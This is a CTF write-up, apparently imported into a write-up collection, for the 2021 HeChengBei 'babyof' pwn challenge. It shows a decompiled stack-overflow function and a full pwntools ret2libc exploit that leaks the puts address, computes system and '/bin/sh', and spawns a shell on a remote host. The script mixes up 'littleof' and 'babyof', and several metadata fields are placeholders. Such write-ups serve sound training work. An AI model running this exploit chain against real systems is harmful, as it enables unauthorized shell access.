---
title: "HeChengBei 2021 babyof"
contest: "ROP_leak_canary_libc_HeChengBei_2021_littleof_babyof"
year: "2021"
difficulty: "medium"
vuln_type: "pwn_rop"
attack_chain: "cpp → thon → 第一个payload: 输出libc上的地址，回到baybyof"
key_payload: "from pwn import*"
one_liner: "HeChengBei 2021 babyof"
lesson: "|"
quality: "medium"
full_path: "ROP_leak_canary_libc_HeChengBei_2021_littleof_babyof-HeChengBei 2021 babyof.full.md"
meta_path: "ROP_leak_canary_libc_HeChengBei_2021_littleof_babyof-HeChengBei 2021 babyof.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "HeChengBei 2021 babyof"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 2
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/DayDayDayDreaming/CTF-detailed-writeups/blob/main/pwn/ROP_leak_canary_libc_HeChengBei_2021_littleof_babyof/plt_got_leak_libc_babyof/readme.md"
wp_author: "DayDayDayDreaming"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（DayDayDayDreaming）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: DayDayDayDreaming"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# HeChengBei 2021 babyof

# HeChengBei 2021 babyof

> 2021 “鹤城杯”河南·鹤壁CTF网络安全挑战赛 初赛 pwn
>
> challenge name: babyof
>
> file: babyof, libc-2.27.so
>
> ld227-3ubuntu1.so and .i64 with comments provided  可以不用看了，程序不长
>
> writeup writer: hexhex16@outlook.com    https://github.com/kokifish



无canary 

1. 第一个payload: 输出libc上的地址，回到baybyof
2. 第二个payload: onegadget





# IDA Analysis

main内基本没做什么，主要逻辑在babyof

```cpp
int babyof()
{
  char buf[64]; // [rsp+0h] [rbp-40h] BYREF

  puts("Do you know how to do buffer overflow?");
  read(0, buf, 256uLL);  // 无canary 第一个payload输出libc上的地址 回到baybyof 第二个payload onegadget
  return puts("I hope you win");
}
```





# Exploit Testing!

```python
from pwn import*
sh = remote("182.116.62.85", 27056)
#sh = process('./littleof')
elf = ELF('./littleof')
libc = ELF('./libc-2.27.so')
#libc = elf.libc
context.log_level='debug'

pop_rdi_ret = 0x0400863
main_addr = 0x0400789
pop_rsi_r15_ret = 0x0400861

payload = 'a'*0x40 + 'b'*8 + p64(pop_rdi_ret) + p64(elf.got['puts']) + p64(elf.plt['puts']) + p64(main_addr)

sh.recvuntil("?")
sh.sendline(payload)

leak = u64(sh.recvuntil('\x7f')[-6:].ljust(8,b'\x00'))
libc_base = leak - libc.symbols['puts']
sys_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + libc.search('/bin/sh\x00').next()

payload = 'c'*(0x50-8) + 'd'*8 + p64(pop_rdi_ret) + p64(binsh_addr) + p64(pop_rsi_r15_ret) + p64(0)*2 + p64(sys_addr)

sh.recvuntil("?")
sh.sendline(payload)

sh.interactive()
```

